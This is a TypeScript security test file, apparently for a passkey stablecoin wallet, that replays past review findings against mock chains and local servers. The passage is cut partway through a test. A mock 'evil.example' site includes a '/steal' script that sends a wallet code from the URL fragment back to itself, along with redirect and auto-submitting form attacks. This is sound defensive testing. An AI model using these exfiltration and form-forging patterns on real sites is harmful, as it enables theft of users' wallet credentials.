// What four independent reviews did to this wallet, replayed on the built window in a real Chromium (and Safari's engine, for what
// only that one does), with real local servers and redirects, simulated passkeys, and a simulated chain and server, so each can go
// wrong in exactly the way it did for the reviewer. Those named r1 failed on f2f29cf, r2 on 8abc838 and r3 on 0711a3c, the code each
// review read: reports/bitcorn-wallet-fixes*.md. r4 is the review of the wallet in the app (4ab2f34) and r5 that of its fixes (2f882c4); most of
// what they found is held by test/server.test.ts and the app's own tests. r6 is the look after that (0581a6d).
//   node checks/attacks.ts [part of a name]
import { chromium, webkit, type Browser, type BrowserContext, type Page } from "playwright-core";
import { build } from "esbuild";
import { createHash, generateKeyPairSync, randomBytes, sign } from "node:crypto";
import { readFileSync } from "node:fs";
import http, { type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { homedir } from "node:os";
import path from "node:path";
import { decodeFunctionData, encodeFunctionResult, getAddress, pad, slice, toHex, type Address, type Hex } from "viem";
import { getUserOperationHash } from "viem/account-abstraction";
import { generatePrivateKey, privateKeyToAddress } from "viem/accounts";
import { buildWindow } from "../build.ts";
import { CHAIN_ID, ENTRY_POINT, factoryAbi, routerAbi, storeName, usdcAbi, WALLET_CODE, walletAbi } from "../src/config.ts";
import * as conversation from "../src/conversation.ts";
import { describe, walletAddress } from "../src/policy.ts";

const { encode, VERSION } = conversation;
const ROOT = path.resolve(import.meta.dirname, "..");
const BOB: Address = "0x90F79bf6EB2c4f870365E785982E1f101E93b906";
const EVE: Address = "0x000000000000000000000000000000000000dEaD";
const TYPES: Record<string, string> = { html: "text/html", js: "text/javascript", css: "text/css", svg: "image/svg+xml", woff2: "font/woff2" };
const NUMBERS = ["nonce", "callGasLimit", "verificationGasLimit", "preVerificationGas", "maxFeePerGas", "maxPriorityFeePerGas"];
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const ref = (n: number): Hex => toHex(n, { size: 32 });
/** The pretend server here pays for everyone, so any ticket will do: test/server.test.ts and checks/chromium.ts have the real one. */
const TICKET = "ab".repeat(24);

await buildWindow();
const client = (wallet: string) => build({ bundle: true, write: false, format: "iife", target: "es2022", logLevel: "error", stdin: { resolveDir: ROOT, loader: "ts", contents: `
  import { createWalletClient } from "./client/node-client.ts";
  const log = (t) => { sessionStorage.setItem("log", (sessionStorage.getItem("log") ?? "") + t + "\\n"); };
  const client = createWalletClient({ walletOrigin: "${wallet}", back: "/stablecoin", ticket: async () => "${TICKET}",
    onAnswer: (a) => log((a.type + " " + (a.code ?? "")).trim()), onSilence: (_, maybe) => log("silence " + maybe) });
  (window as any).ask = (what, way) => client.ask(what, way);
  client.resume();` } }).then((r) => r.outputFiles[0].text);
let browser: Browser = await chromium.launch({
  executablePath: `${homedir()}/.cache/ms-playwright/chromium-1223/chrome-linux64/chrome`,
  args: ["--host-resolver-rules=MAP umbrel.local 127.0.0.1, MAP evil.example 127.0.0.1, MAP * ~NOTFOUND , EXCLUDE localhost"],
});

/** One attack's own chain, servers and browsers, so that they can all run at once. */
async function world() {
  const lines: string[] = [];
  let failed = 0;
  const show = (name: string, ok: boolean, detail: unknown = "") => { if (!ok) failed++; lines.push(`${ok ? "ok  " : "FAIL"} ${name}  [${String(detail).replaceAll(/\s+/g, " ").slice(0, 420)}]`); };

  // ── A chain with nothing on it but these wallets: the contract's own rules for keys and nonces ──
  interface OnChain { next: number; owners: Map<number, Hex>; nonce: number }
  const chain = new Map<string, OnChain>();
  const ran = new Map<string, { success: boolean; txHash: Hex }>();
  /** Set to make something go wrong. `sendSays`: the answer to a send that did go through. `blind`: nobody can say what became of anything. `before`: what the server says of the ticket: whether another page used it before. */
  const w = { moved: [] as { kind: string; amount: bigint; recipient: Address }[], failNext: false, sendSays: null as string | null, blind: false, readsFail: false, noCode: false, nodeTakes: 0, feeOf: 400n, prepared: 0, before: false as boolean | undefined };
  const on = (a: string) => chain.get(a.toLowerCase());
  const hashOf = (op: any): Hex => getUserOperationHash({ chainId: CHAIN_ID, entryPointAddress: ENTRY_POINT, entryPointVersion: "0.6", userOperation: { ...op, ...Object.fromEntries(NUMBERS.map((f) => [f, BigInt(op[f])])) } });
  function apply(op: any): boolean {
    const self = op.sender.toLowerCase();
    let it = chain.get(self);
    if (Number(op.nonce) !== (it?.nonce ?? 0)) return false; // AA25: a used nonce
    if (op.initCode !== "0x") {
      // Making the contract is part of the check before the run, so it stays even when the run fails.
      it = { next: 1, owners: new Map([[0, decodeFunctionData({ abi: factoryAbi, data: slice(op.initCode as Hex, 20) }).args[0][0]]]), nonce: 0 };
      chain.set(self, it);
    }
    it!.nonce++;
    ran.set(hashOf(op), { success: !w.failNext, txHash: ref(ran.size + 1) });
    if (w.failNext) { w.failNext = false; return true; }
    for (const c of decodeFunctionData({ abi: walletAbi, data: op.callData }).args![0] as readonly { target: string; data: Hex }[]) {
      if (c.target.toLowerCase() !== self) continue;
      const d = decodeFunctionData({ abi: walletAbi, data: c.data });
      if (d.functionName === "addOwnerPublicKey") it!.owners.set(it!.next++, `${d.args[0]}${d.args[1].slice(2)}`);
      if (d.functionName === "removeOwnerAtIndex") {
        if (it!.owners.get(Number(d.args[0]))?.toLowerCase() !== d.args[1].toLowerCase()) throw new Error("WrongOwnerAtIndex");
        it!.owners.delete(Number(d.args[0]));
      }
    }
    const what = describe({ sender: op.sender, initCode: op.initCode, callData: op.callData });
    if (what.kind === "pay" || what.kind === "send") w.moved.push(what);
    return true;
  }
  const abi = [...walletAbi, ...usdcAbi, ...routerAbi] as const;
  function rpc({ id, method, params }: any) {
    const answer = (result: unknown) => ({ jsonrpc: "2.0", id, result });
    if (method === "eth_chainId") return answer(toHex(CHAIN_ID));
    if (method === "eth_getCode") return answer(on(params[0]) && !w.noCode ? WALLET_CODE : "0x");
    const { to, data } = params[0];
    const d = decodeFunctionData({ abi, data }) as unknown as { functionName: string; args: any[] };
    const fee = d.functionName === "quoteFee" ? d.args[0] / w.feeOf : 0n;
    const said: Record<string, () => unknown> = {
      nextOwnerIndex: () => BigInt(on(to)!.next), ownerAtIndex: () => on(to)!.owners.get(Number(d.args[0])) ?? "0x",
      balanceOf: () => 50_000_000n, paused: () => false, quoteFee: () => [fee, d.args[0] - fee], currentWindowVolume: () => 0n,
    };
    return answer(encodeFunctionResult({ abi, functionName: d.functionName, result: (said[d.functionName] ?? (() => 10n ** 15n))() } as any));
  }
  function serverSays(route: string, body: any): [number, unknown] {
    if (route === "/rpc") return w.readsFail && body.method !== "eth_chainId" ? [502, { error: "sponsor_down" }] : [200, rpc(body)];
    if (route === "/sponsor/prepare") {
      const { ticket: _, page: __, ...given } = body;
      w.prepared++;
      const op = { ...given, nonce: toHex(on(body.sender)?.nonce ?? 0), callGasLimit: "0x1", verificationGasLimit: "0x1", preVerificationGas: "0x1", maxFeePerGas: "0x1", maxPriorityFeePerGas: "0x1", paymasterAndData: `0x${"99".repeat(20)}` };
      return [200, { op, block: "0x1", until: 0, before: w.before }];
    }
    if (route === "/sponsor/send") {
      if (!apply(body)) return [409, { error: "would_fail" }];
      return w.sendSays ? [502, { error: w.sendSays }] : [200, { hash: hashOf(body) }];
    }
    const done = w.blind ? undefined : ran.get(body.hash);
    if (done) return [200, { state: "done", ...done }];
    return [200, !w.blind && (on(body.sender)?.nonce ?? 0) > Number(body.nonce) ? { state: "never" } : { state: "waiting", block: body.block }];
  }

  // ── The sites: ours, the node's, another private app that shows links people post and has a link shortener, and a public one ──
  const stops: http.Server[] = [];
  const serve = async (host: string, on: (q: IncomingMessage, r: ServerResponse, u: URL) => unknown) => {
    const s = http.createServer((q, r) => void on(q, r, new URL(q.url!, "http://x")));
    await new Promise<void>((ok) => s.listen(0, "127.0.0.1", ok));
    stops.push(s);
    return `http://${host}:${(s.address() as AddressInfo).port}`;
  };
  const say = (r: ServerResponse, type: string, body: string | Buffer, status = 200) => r.writeHead(status, { "content-type": type, "cache-control": "no-store", "referrer-policy": "strict-origin-when-cross-origin" }).end(body);
  const to = (r: ServerResponse, location: string, status = 302) => r.writeHead(status, { location, "cache-control": "no-store" }).end();
  const WALLET = await serve("localhost", async (q, r, u) => {
    let body = "";
    if (q.method === "POST") for await (const x of q) body += x;
    if (q.method === "POST" && u.pathname !== "/") { const [status, json] = serverSays(u.pathname, JSON.parse(body)); return say(r, "application/json", JSON.stringify(json), status); }
    const file = u.pathname === "/" ? "index.html" : u.pathname.slice(1);
    try {
      const data = readFileSync(path.join(ROOT, "dist", file));
      const { withAsk } = conversation as { withAsk?: typeof conversation.withAsk };
      say(r, TYPES[file.split(".").at(-1)!], q.method === "POST" && withAsk ? withAsk(String(data), q.headers.origin ?? null, new URLSearchParams(body).get("ask")) : data);
    } catch { say(r, "text/plain", "", 404); }
  });
  const script = await client(WALLET);
  const NODE = await serve("umbrel.local", async (_, r, u) => {
    if (u.pathname === "/page.js") return say(r, TYPES.js, script);
    await sleep(w.nodeTakes);
    say(r, TYPES.html, `<h1>node</h1><script src="/page.js"></script>`);
  });
  /** What the public site asks for, and what it got hold of. */
  const evil = { ask: {} as object, stolen: null as string | null };
  const EVIL = await serve("evil.example", (_, r, u) => {
    const ask = encode({ v: VERSION, id: "e", back: "/s/recipe", ...evil.ask, ...(evil.stolen ? { code: evil.stolen } : {}) });
    if (u.pathname === "/recipe") return to(r, `${WALLET}/#ask=${ask}`);
    if (u.pathname === "/form") return say(r, TYPES.html, `<form method="post" action="${WALLET}/"><input name="ask" value="${ask}"></form><script>document.forms[0].submit()</script>`);
    if (u.pathname === "/pass-on") return to(r, `${WALLET}/`, 307);
    if (u.pathname === "/steal") return say(r, TYPES.html, `<script>fetch("/got?" + location.hash.slice(8)).then(() => history.back())</script>`);
    if (u.pathname === "/got") evil.stolen = JSON.parse(Buffer.from(u.search.slice(1), "base64url").toString()).code ?? null;
    say(r, "text/plain", "");
  });
  const APP = await serve("umbrel.local", (_, r, u) => {
    if (u.pathname === "/s/recipe") return to(r, `${EVIL}/steal`);
    // A form on it that somebody else can point where they like.
    if (u.pathname === "/post") return say(r, TYPES.html, `<form method="post" action="${EVIL}/pass-on"><input name="ask" value="${encode({ v: VERSION, id: "e", back: "/", ...evil.ask })}"></form><script>document.forms[0].submit()</script>`);
    say(r, TYPES.html, `<h1>another app on the same box</h1><a id="link" href="${EVIL}/recipe">a link someone posted</a> <a id="link2" href="${EVIL}/form">and another</a>`);
  });

  // ── The people ──
  const contexts: BrowserContext[] = [];
  const visitor = async () => { const c = await browser.newContext(); c.setDefaultTimeout(9000); contexts.push(c); return c; };
  const device = async (p: Page) => {
    const cdp = await p.context().newCDPSession(p);
    await cdp.send("WebAuthn.enable");
    const add = async (transport: "internal" | "usb" | "ble") => (await cdp.send("WebAuthn.addVirtualAuthenticator", { options: { protocol: "ctap2", transport, hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true } })).authenticatorId;
    const id = await add("internal");
    return {
      first: id, add,
      /** A simulated key otherwise answers every prompt by itself. */
      at: (authenticatorId: string, enabled: boolean) => cdp.send("WebAuthn.setAutomaticPresenceSimulation", { authenticatorId, enabled }),
      keys: async (authenticatorId = id) => (await cdp.send("WebAuthn.getCredentials", { authenticatorId })).credentials,
      put: (credential: any, authenticatorId = id) => cdp.send("WebAuthn.addCredential", { authenticatorId, credential }),
      gone: (authenticatorId: string) => cdp.send("WebAuthn.removeVirtualAuthenticator", { authenticatorId }),
      /** It never says that it checked who is holding it. */
      checksNobody: (authenticatorId: string) => cdp.send("WebAuthn.setResponseOverrideBits", { authenticatorId, isBadUV: true }),
    };
  };
  type Device = Awaited<ReturnType<typeof device>>;
  /** The approve screen has another heading when the same payment is asked for again and hasn't gone. */
  const AGAIN: Record<string, RegExp> = { "Approve this payment": /Approve this payment|This payment hasn't gone/, "Move this money out?": /Move this money out\?|This money hasn't moved/ };
  const title = (p: Page, text: string) => p.locator("h1", { hasText: AGAIN[text] ?? text }).waitFor();
  const there = (p: Page, css: string, timeout = 3000) => p.locator(css).first().waitFor({ timeout }).then(() => true, () => false);
  const screen = (p: Page) => p.locator("body").innerText();
  const problem = async (p: Page, text = "") => { const e = p.locator(".problem:not(:empty)", { hasText: text }).first(); await e.waitFor(); return e.innerText(); };
  const fromNode = async (p: Page, what: object) => { await p.goto(`${NODE}/stablecoin`); await p.evaluate((x) => (window as any).ask(x, "tab"), what); };
  const nodeLog = async (p: Page) => (await p.evaluate(() => sessionStorage.getItem("log") ?? "")).trim();
  const newest = () => [...chain.keys()].at(-1)!;
  const passkeysOn = (a: string) => [...on(a)!.owners.values()].filter((o) => o.length === 130);
  const PAY = (n = 7, over = {}) => ({ type: "pay", address: getAddress(newest()), recipient: BOB, amount: "1000000", tradeRef: ref(n), ...over });
  /** The reviewed code had no such step. */
  const tryIt = async (p: Page) => { if (await there(p, "#try-passkey")) await p.click("#try-passkey"); };
  const makeWithWords = async (p: Page): Promise<string> => {
    await fromNode(p, { type: "open" });
    await p.click("#backup-words");
    const words = await p.locator("#words li").allInnerTexts();
    await p.click("#words-done");
    await p.fill("#recovery-words", words.join(" "));
    await p.click("#check");
    await p.click("#make-passkey");
    await p.waitForURL(`${NODE}/stablecoin`);
    await p.evaluate(() => sessionStorage.removeItem("log"));
    return words.join(" ");
  };
  /**
   * A wallet as it could be made until 2027-01-01: with a second device and no words. No page makes one any more, so its keys are put on this chain by hand, and its two passkeys on the devices.
   * `halfway`: its making had stopped, so only the key it started from is on it.
   */
  const oldWallet = (halfway = false) => {
    const starter = privateKeyToAddress(generatePrivateKey());
    const self = walletAddress(starter);
    const passkeys = [0, 1].map(() => {
      const { privateKey, publicKey } = generateKeyPairSync("ec", { namedCurve: "P-256" });
      const { x, y } = publicKey.export({ format: "jwk" });
      const userHandle = Buffer.concat([Buffer.from(`02${self.slice(2)}`, "hex"), randomBytes(16)]).toString("base64");
      const credential = { credentialId: randomBytes(16).toString("base64"), isResidentCredential: true, rpId: "localhost", privateKey: privateKey.export({ format: "der", type: "pkcs8" }).toString("base64"), userHandle, signCount: 1 };
      return { key: `0x${Buffer.from(x!, "base64url").toString("hex")}${Buffer.from(y!, "base64url").toString("hex")}` as Hex, credential };
    });
    const start: [number, Hex] = [0, pad(starter)];
    const both = passkeys.map(({ key }, i): [number, Hex] => [i + 1, key]);
    chain.set(self.toLowerCase(), { next: halfway ? 1 : 3, owners: new Map(halfway ? [start] : both), nonce: 1 });
    return { self, start, both, passkeys };
  };
  /** One of those, opened in this browser before, with its second passkey on a security key. */
  const makeWithDevice = async (p: Page, d: Device): Promise<string> => {
    const { self, both, passkeys: [daily, second] } = oldWallet();
    const usb = await d.add("usb");
    await d.put(daily.credential);
    await d.put(second.credential, usb);
    await p.goto(`${WALLET}/wallet.css`);
    await p.evaluate(([at, wallet, address, keys]) => { localStorage.setItem(at, wallet); localStorage.setItem("bitcorn-wallet-keys", JSON.stringify({ [address]: keys })); }, [storeName("bitcorn-wallet"),
      JSON.stringify({ address: self, id: Buffer.from(daily.credential.credentialId, "base64").toString("base64url"), publicKey: daily.key, ownerIndex: 1, way: "device" }), self, both.map(([, key]) => key)] as const);
    return usb;
  };
  const pay = async (p: Page, what: object) => { await fromNode(p, what); await title(p, "Approve this payment"); await p.click("#approve"); };
  /** "I lost my passkey", with one that works, up to where the new one is made on the device `onto`. */
  const recoverWith = async (p: Page, d: Device, by: string, onto: string) => {
    await d.at(onto, false);
    await p.goto(WALLET);
    await p.click("#recover");
    await p.click("#recover-device");
    await title(p, "Set up this device");
    const told = await screen(p);
    await d.at(by, false);
    await d.at(onto, true);
    await p.click("#make-passkey");
    await tryIt(p);
    await title(p, "Now approve it");
    await d.at(by, true);
    await d.at(onto, false);
    return `${told} ${await screen(p)}`;
  };
  /** What a clean browser says to a device that has only this passkey. */
  const opens = async (credential: any) => {
    const p = await (await visitor()).newPage();
    await (await device(p)).put(credential);
    await p.goto(WALLET);
    await p.click("#find");
    return Promise.race([p.locator("#send-out").waitFor().then(() => "opens", (e) => String(e)), problem(p)]);
  };
  const openWindow = async (p: Page, d: Device, what: object) => {
    const [win] = await Promise.all([p.context().waitForEvent("page"), p.evaluate((x) => (window as any).ask(x, "window"), what)]);
    await (await device(win)).put((await d.keys())[0]);
    return win;
  };
  /**
   * Safari's engine: a page with a wallet already on the chain. It has no simulated passkeys, so plain code answers for this one.
   * It can't be told where umbrel.local is either, so the node page is at 127.0.0.1.
   */
  const safari = async () => {
    const p = await (await visitor()).newPage();
    const starter = privateKeyToAddress(ref(77));
    const self = walletAddress(starter);
    const { privateKey, publicKey } = generateKeyPairSync("ec", { namedCurve: "P-256" });
    const { x, y } = publicKey.export({ format: "jwk" });
    const key: Hex = `0x${Buffer.from(x!, "base64url").toString("hex")}${Buffer.from(y!, "base64url").toString("hex")}`;
    chain.set(self.toLowerCase(), { next: 2, owners: new Map([[0, pad(starter)], [1, key]]), nonce: 1 });
    await p.exposeFunction("signFor", (challenge: number[]) => {
      const client = Buffer.from(JSON.stringify({ type: "webauthn.get", challenge: Buffer.from(challenge).toString("base64url"), origin: WALLET, crossOrigin: false }));
      const data = Buffer.concat([createHash("sha256").update("localhost").digest(), Buffer.from([5, 0, 0, 0, 0])]);
      return [client, data, sign("sha256", Buffer.concat([data, createHash("sha256").update(client).digest()]), privateKey)].map((b) => [...b]);
    });
    await p.addInitScript(([wallet, address, publicKey, kept]) => {
      if (location.origin !== wallet) return;
      Object.defineProperty(navigator, "credentials", { value: { async get({ publicKey: { challenge: c } }: any) {
        const [clientDataJSON, authenticatorData, signature] = (await (window as any).signFor([...new Uint8Array(c.buffer ?? c)])).map((b: number[]) => new Uint8Array(b).buffer);
        return { id: "AAAA", type: "public-key", response: { clientDataJSON, authenticatorData, signature, userHandle: null } };
      } } });
      if (!localStorage.getItem(kept)) localStorage.setItem(kept, JSON.stringify({ address, id: "AAAA", publicKey, ownerIndex: 1, way: "words" }));
    }, [WALLET, self, key, storeName("bitcorn-wallet")] as const);
    const node = `${NODE.replace("umbrel.local", "127.0.0.1")}/stablecoin`;
    return {
      p, node,
      /** The request, up to the member's tap, with the node too slow to come back to: what the member sees stays the wallet. */
      ask: async (what: object) => {
        w.nodeTakes = 0;
        await p.goto(node);
        await p.evaluate((x) => (window as any).ask(x, "tab"), what);
        await title(p, what && (what as any).type === "pay" ? "Approve this payment" : "Move this money out?");
        w.nodeTakes = 60_000;
      },
      // Tapped from inside, because the page then leaves for the node, and a test tool would wait for that.
      approve: async () => { await p.locator("#approve:enabled").waitFor(); await p.evaluate(() => { setTimeout(() => document.querySelector<HTMLElement>("#approve")!.click(), 50); }); await sleep(3000); },
      /** The browser's own reload button. What it shows, and whether it asks for the money again. */
      reload: async () => {
        void p.reload({ timeout: 9000 }).catch(() => {});
        await sleep(2500);
        await p.locator("#approve, #leave, #close, #send-out, #earlier-next").first().waitFor({ timeout: 12_000 });
        return { said: await p.locator("main").innerText(), asks: (await p.locator("#approve").count()) > 0 };
      },
      /** Back to a node that answers now, and what it was told. */
      back: async () => { w.nodeTakes = 0; await p.click("#leave, #close"); await p.waitForURL(node); await sleep(300); return nodeLog(p); },
    };
  };
  const stop = async () => { for (const c of contexts) await c.close(); for (const s of stops) { s.closeAllConnections(); s.close(); } };
  const where = async () => { for (const c of contexts) for (const p of c.pages()) lines.push(`     ${p.url().slice(0, 60)} => ${(await screen(p).catch(() => "")).slice(0, 300).replaceAll("\n", " | ")}`); };
  return { w, show, lines, failures: () => failed, on, chain, WALLET, NODE, APP, evil, visitor, device, title, there, screen, problem, fromNode, nodeLog, newest, passkeysOn, PAY, tryIt, makeWithWords, oldWallet, makeWithDevice, pay, recoverWith, opens, openWindow, safari, stop, where };
}
type World = Awaited<ReturnType<typeof world>>;

const NO_DISK = "can't save a lasting note";
const attacks: Record<string, (x: World) => Promise<void>> = {
  // Review F, 1: a browser that died kept the note that a payment was asked for, and not the one that it left.
  "disk: the record of a payment is lost with the browser": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    x.w.blind = true;
    await x.pay(p, x.PAY(1, { nth: 1 }));
    for (let i = 0; i < 100 && !x.w.moved.length; i++) await sleep(50);
    await forgetRecord(p, x.WALLET);
    await x.fromNode(p, x.PAY(1, { nth: 2 }));
    await p.locator("#approve, #leave, #close").first().waitFor({ timeout: 12_000 });
    const said = await x.screen(p);
    x.show("asked for again, the wallet knows that it may have gone, and doesn't offer it", !(await p.locator("#approve").count()) && said.includes("may have been sent"), said);
    x.w.blind = false;
    await x.fromNode(p, x.PAY(1, { nth: 3 }));
    await p.locator("#approve, #leave, #close").first().waitFor({ timeout: 12_000 });
    const later = await x.screen(p);
    x.show("and once the network says so, that it went", !(await p.locator("#approve").count()) && later.includes("already sent") && x.w.moved.length === 1, later);
  },
  // Review F, 3: one window, its data cleared after the money went, and the same request once more. Here our server says so: its ticket was used before.
  "cleared: the same request again, and only our server knows of the first time": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    x.w.before = true;
    await x.fromNode(p, x.PAY(1, { nth: 1 }));
    await x.title(p, "Approve this payment");
    const said = await x.screen(p);
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    x.show("the wallet says that it doesn't remember, and its no isn't one for the page", said.includes("doesn't remember what came of it") && (await x.nodeLog(p)).endsWith("unsure"), `${said} => ${await x.nodeLog(p)}`);
    x.w.before = false;
    await x.fromNode(p, x.PAY(1, { nth: 2 }));
    await x.title(p, "Approve this payment");
    const later = await x.screen(p);
    x.show("nor does it, asked for anew", later.includes("doesn't remember what came of it"), later);
    await x.fromNode(p, x.PAY(2, { nth: 1 }));
    await x.title(p, "Approve this payment");
    const other = await x.screen(p);
    x.show("another payment has nothing to do with that", !other.includes("doesn't remember what came of it"), other);
    // A ticket that has ended and is forgotten. A move goes on without one, so nobody can say that this request is new.
    x.w.before = undefined;
    await x.fromNode(p, x.PAY(0, { type: "send", tradeRef: undefined, id: "m1", nth: 1 }));
    await x.title(p, "Move this money out?");
    const silent = await x.screen(p);
    x.show("and when our server can't tell, the wallet doesn't take that for a first time", silent.includes("doesn't remember what came of it"), silent);
  },
  // The same where no record can be put on the disk: a browser without one, one that turns it down, and one that never answers.
  "disk: a browser that can't put a record on its disk": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    /** A page in which the disk behaves like this. `sent`: only when the record itself is written. */
    const page = async (how: "none" | "full" | "stuck", when: "always" | "sent" = "always") => {
      const q = await c.newPage();
      await (await x.device(q)).put((await d.keys())[0]);
      await q.addInitScript(([how, when]) => {
        if (how === "none") return void Object.defineProperty(self, "indexedDB", { get() { throw new DOMException("no", "SecurityError"); } });
        const put = IDBObjectStore.prototype.put;
        const open = IDBFactory.prototype.open;
        let opened = 0;
        if (how === "full") IDBObjectStore.prototype.put = function (...x) { if (when === "always" || this.name === "sent") throw new DOMException("full", "QuotaExceededError"); return put.apply(this, x); };
        // The first two are to read what is there, and to try whether it takes a record.
        else IDBFactory.prototype.open = function (...x) { return when === "sent" && opened++ < 2 ? open.apply(this, x) : (new EventTarget() as IDBOpenDBRequest); };
      }, [how, when] as const);
      return q;
    };
    let n = 1;
    for (const how of ["none", "full", "stuck"] as const) {
      const [q, went] = [await page(how), x.w.moved.length];
      await x.fromNode(q, x.PAY(n, { nth: 1 }));
      await x.title(q, "Approve this payment");
      const said = await x.screen(q);
      await q.click("#cancel");
      await q.waitForURL(`${x.NODE}/stablecoin`);
      await x.fromNode(q, x.PAY(n++, { nth: 2 }));
      await x.title(q, "Approve this payment");
      const again = await x.screen(q);
      await q.click("#approve");
      await q.waitForURL(`${x.NODE}/stablecoin`);
      x.show(`${how}: the member is told before they approve, asked again it says that it can't know, and it can be paid`, said.includes(NO_DISK) && again.includes("doesn't remember what came of it") && !again.includes("hasn't gone") && x.w.moved.length === went + 1, `${said} => ${again}`);
    }
    for (const how of ["full", "stuck"] as const) {
      const [q, went] = [await page(how, "sent"), x.w.moved.length];
      await x.fromNode(q, x.PAY(n++, { nth: 1 }));
      await x.title(q, "Approve this payment");
      const said = await x.screen(q);
      await q.click("#approve");
      await q.locator("#close").waitFor({ timeout: 15_000 });
      const stopped = await x.screen(q);
      await q.click("#close");
      await q.waitForURL(`${x.NODE}/stablecoin`);
      await sleep(300);
      x.show(`${how}, and only when the payment is about to go: it is stopped, and the node hears that nothing was sent`, !said.includes(NO_DISK) && stopped.includes("couldn't save a note") && stopped.includes("Nothing was sent") && (await x.nodeLog(q)).endsWith("failed not_noted") && x.w.moved.length === went, `${stopped} => ${await x.nodeLog(q)}`);
    }
    // On its own, with no node: stopped the same way, and it can go right there once the member has been told.
    const q = await page("full", "sent");
    await q.goto(x.WALLET);
    await q.click("#send-out");
    await q.fill("#send-to", BOB);
    await q.fill("#send-amount", "1");
    await q.click("#review");
    await q.click("#earlier-next", { timeout: 1500 }).catch(() => {});
    await q.click("#approve");
    await q.click("#retry");
    await q.locator("#approve").waitFor();
    const [told, before] = [await x.screen(q), x.w.moved.length];
    await q.click("#approve");
    await x.title(q, "Sent");
    x.show("money moved out from the wallet's own page: stopped, told, and then it goes", told.includes(NO_DISK) && x.w.moved.length === before + 1, told);
  },
  // Review B of the simple wallet: "check it with them, by phone", and after 90 seconds the address was gone. Since 2027-01-01 nothing is asked for behind the screen: an open one held room in everybody's day for 12 minutes.
  "r7 a long call about the address": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    await p.clock.install();
    const kept = () => p.evaluate(() => (window as any).same.isConnected && document.querySelector("dl")!.textContent);
    const unlocks = async () => (await d.keys())[0].signCount;
    const wait = async (minutes: number) => { for (let i = 0; i < minutes * 2; i++) { await p.clock.runFor(30_000); await sleep(30); } };
    const open = async (n: number) => {
      await x.fromNode(p, x.PAY(n));
      await x.title(p, "Approve this payment");
      await p.evaluate(() => { (window as any).same = document.querySelector(".whom .address"); });
      return x.w.prepared;
    };
    let before = await open(1);
    await wait(30);
    const said = await x.screen(p);
    x.show("half an hour later the address and the figures are still there, and nothing is said about it", /\$1\.00/.test(String(await kept())) && !(await p.locator(".problem:not(:empty)").count()) && !/fee changed/.test(said), said);
    x.show("and nothing was asked for behind it, so the room it held has come back", x.w.prepared === before, x.w.prepared - before);
    await p.click("#approve");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    x.show("the member's tap gets a new price, and with the same figures it pays", x.w.prepared - before === 1 && x.w.moved.length === 1, `${x.w.prepared - before} asked, ${x.w.moved.length} moved`);

    before = await open(2);
    x.w.feeOf = 100n;
    await wait(4);
    const [old, asked, used] = [await kept(), x.w.prepared - before, await unlocks()];
    await p.click("#approve");
    const told = await x.problem(p);
    x.show("with a fee that moved meanwhile the tap says so, beside the new figures; the address stays, nothing was unlocked and nothing went", asked === 0 && String(old).includes("(0.25%)") && told.includes("BitCorn's fee changed") && String(await kept()).includes("(1%)")
      && (await unlocks()) === used && x.w.moved.length === 1, `${old} => ${await kept()}, ${(await unlocks()) - used} unlocks`);
    await p.click("#approve");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    x.show("and a second yes, to the new figures, pays", x.w.moved.length === 2 && (await unlocks()) > used, x.w.moved.length);
  },
  "r1 the 12 words turn off every passkey": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    const words = await x.makeWithWords(p);
    const wallet = x.newest();
    const stolen = [(await d.keys())[0]];
    // "I lost my passkey" with a passkey that isn't lost. It adds one, and may not say one was turned off.
    const usb = await d.add("usb");
    await x.recoverWith(p, d, d.first, usb);
    await p.click("#approve");
    await x.title(p, "You're back in");
    const claims = await p.locator("main").innerText();
    stolen.push((await d.keys(usb))[0]);
    x.show("adding a passkey turns none off, and doesn't say it did", x.passkeysOn(wallet).length === 2 && !/was turned off and|were turned off/.test(claims), claims);
    // A thief may also have put on a key of another kind, with software of their own.
    x.on(wallet)!.owners.set(x.on(wallet)!.next++, pad(EVE));
    const q = await (await x.visitor()).newPage();
    await x.device(q);
    await q.goto(x.WALLET);
    await q.click("#recover");
    await q.click("#recover-words");
    await q.fill("#recovery-words", words);
    await q.click("#words-open");
    await q.click("#make-passkey");
    await x.tryIt(q);
    await x.title(q, "You're back in");
    x.show("after the 12 words: one new passkey, the words, and nothing else", x.on(wallet)!.owners.size === 2 && x.passkeysOn(wallet).length === 1, await q.locator("main").innerText());
    await q.click("#ready");
    await q.locator("#send-out").waitFor();
    const home = await q.locator("main").innerText();
    x.show("the member can see how many keys the wallet has", home.includes("1 passkey and your 12 words"), /What opens this wallet\n(.*)/.exec(home)?.[1]);
    for (const [i, credential] of stolen.entries()) { const said = await x.opens(credential); x.show(`old passkey ${i + 1} no longer opens it`, said.includes("doesn't open this wallet"), said); }
  },
  "r1 a second-device wallet is whole or unusable": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    const { self, start, both, passkeys: [daily, second] } = x.oldWallet(true);
    await d.put(daily.credential);
    // Its making stopped halfway, and the key that could finish it was only in that window: told it isn't finished, and a new one can be made from the same screen.
    await x.fromNode(p, { type: "open" });
    await p.click("#find");
    const unfinished = await x.problem(p);
    x.show("left halfway: said not to be finished, and can be started over", unfinished.includes("finished") && await p.locator("#backup-words").isEnabled(), unfinished);
    x.chain.set(self.toLowerCase(), { next: 3, owners: new Map(both), nonce: 2 });
    x.show("finished: the second device alone opens it", (await x.opens(second.credential)) === "opens");
    await x.fromNode(p, x.PAY());
    await p.click("#find");
    await p.click("#approve");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    x.show("and it pays", x.w.moved.length === 1, x.w.moved.length);
    // The starting key and one passkey: two keys, and no way back in.
